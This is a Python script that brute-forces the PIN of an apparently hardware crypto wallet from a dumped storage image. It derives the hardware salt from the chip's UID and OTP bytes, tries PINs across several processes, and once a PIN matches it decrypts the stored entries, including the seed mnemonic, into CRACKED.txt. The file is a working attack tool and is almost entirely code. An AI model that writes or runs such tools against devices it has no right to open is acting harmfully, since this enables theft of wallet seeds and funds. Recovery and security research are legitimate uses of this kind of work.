#!/usr/bin/env python
"""crack_brute.py - offline PIN search on this computer (several processes), for a storage image already on disk.
Read-only.  Uses decrypt_storage.py's key derivation and check (validated against the built firmware on
2026-12-02), so nothing about the crypto is re-implemented here.

  python crack_brute.py <storage image> --uid <hex> --otp3 <hex> --name chip-4 [--lengths 1-6] [--alphabet 123456789]
                         [--kdfs 5,4] [--procs 7]
--uid / --otp3 are the bytes AS DUMPED (0x1FFF7A10, OTP block 3); the UID words are put in the firmware's order here
(decrypt_storage.hw_salt_from_dump - until 2026-12-02 21:10 this tool hashed the dump order and could not match a real chip).
The PIN (if found) is printed; the decrypted mnemonic (0x0102) is written to chips/<name>/CRACKED.txt, not printed.
"""
import argparse, hashlib, itertools, os, struct, sys, time
from multiprocessing import Pool
import decrypt_storage as D
import bl_norcow_parse as P

ap = argparse.ArgumentParser()
ap.add_argument('image'); ap.add_argument('--uid', required=True); ap.add_argument('--otp3', required=True)
ap.add_argument('--name', default='chip'); ap.add_argument('--lengths', default='1-6'); ap.add_argument('--alphabet', default='123456789')
ap.add_argument('--kdfs', default='5,4'); ap.add_argument('--procs', type=int, default=7)
a = ap.parse_args()
img = open(a.image, 'rb').read()
items = {k: v for off, k, ln, v in P.walk(img, 8) if k != 0 and ln >= 0}
ED = items[D.K_EDEK_PVC]
# the UID's three words in the order the firmware reads them (0x1FFF7A18, A14, A10) - see decrypt_storage.hw_salt_from_dump
HW = D.hw_salt_from_dump(bytes.fromhex(a.uid), bytes.fromhex(a.otp3))
lo, hi = (int(x) for x in a.lengths.split('-'))
KDFS = [int(x) for x in a.kdfs.split(',')]

def work(job):
    pin, v = job
    got = D.try_pin(pin, HW, ED, v)
    return (pin, v, got) if got else None

def candidates():
    for n in range(lo, hi + 1):
        for t in itertools.product(a.alphabet, repeat=n):
            yield ''.join(t)

def main():
    total = sum(len(a.alphabet) ** n for n in range(lo, hi + 1)) * len(KDFS)
    print('[.] %s: storage %s, PIN lengths %d-%d over %r, KDFs %s = %d tries (%d processes)' % (
        a.name, a.image, lo, hi, a.alphabet, KDFS, total, a.procs), flush=True)
    t0 = time.time(); n = 0; hit = None
    def jobs():
        for pin in candidates():
            for v in KDFS:
                yield (pin, v)
    with Pool(a.procs) as pool:
        for res in pool.imap_unordered(work, jobs(), chunksize=300):
            n += 1
            if n % 20000 == 0:
                el = time.time() - t0
                print('[.] %d of %d tries in %.0f s (%.0f tries/s; %.0f min left)' % (n, total, el, n / el, (total - n) / (n / el) / 60), flush=True)
            if res:
                hit = res
                pool.terminate()
                break
    if not hit:
        print('[=] NOT FOUND: %d tries in %.0f s' % (n, time.time() - t0), flush=True); sys.exit(1)
    pin, v, got = hit
    dek, sak = got
    print('[***] PIN FOUND: %s  (KDF v%d, %d tries, %.0f s)' % (pin, v, n, time.time() - t0), flush=True)
    out = os.path.join('chips', a.name, 'CRACKED.txt')
    with open(out, 'w') as f:
        f.write('PIN: %s\n' % pin)
        # only entries the firmware stores encrypted: app 0x01..0x7F (app 0 holds the plain storage
        # bookkeeping, 0x80 and up is public), and only those long enough to hold IV + tag.
        # (2026-12-02: the first version also tried the 1-byte public flag 0x8105 and crashed after
        # the PIN had been found - found by a known-answer test, not by the real run.)
        os.makedirs(os.path.dirname(out), exist_ok=True)
        for k, data in sorted(items.items()):
            if 0x01 <= (k >> 8) <= 0x7F and len(data) >= 28:
                pt = D.decrypt_entry(k, data, dek)
                if pt is not None:
                    f.write('0x%04X (%d bytes): %s\n' % (k, len(pt), pt.decode(errors='replace')))
                    if k == D.K_MNEMONIC:
                        print('[+] mnemonic entry 0x%04X decrypted: %d words (written to %s, not printed)' % (k, len(pt.split()), out), flush=True)
                    else:
                        print('[+] entry 0x%04X decrypted (%d bytes) -> %s' % (k, len(pt), out), flush=True)

if __name__ == '__main__':
    main()
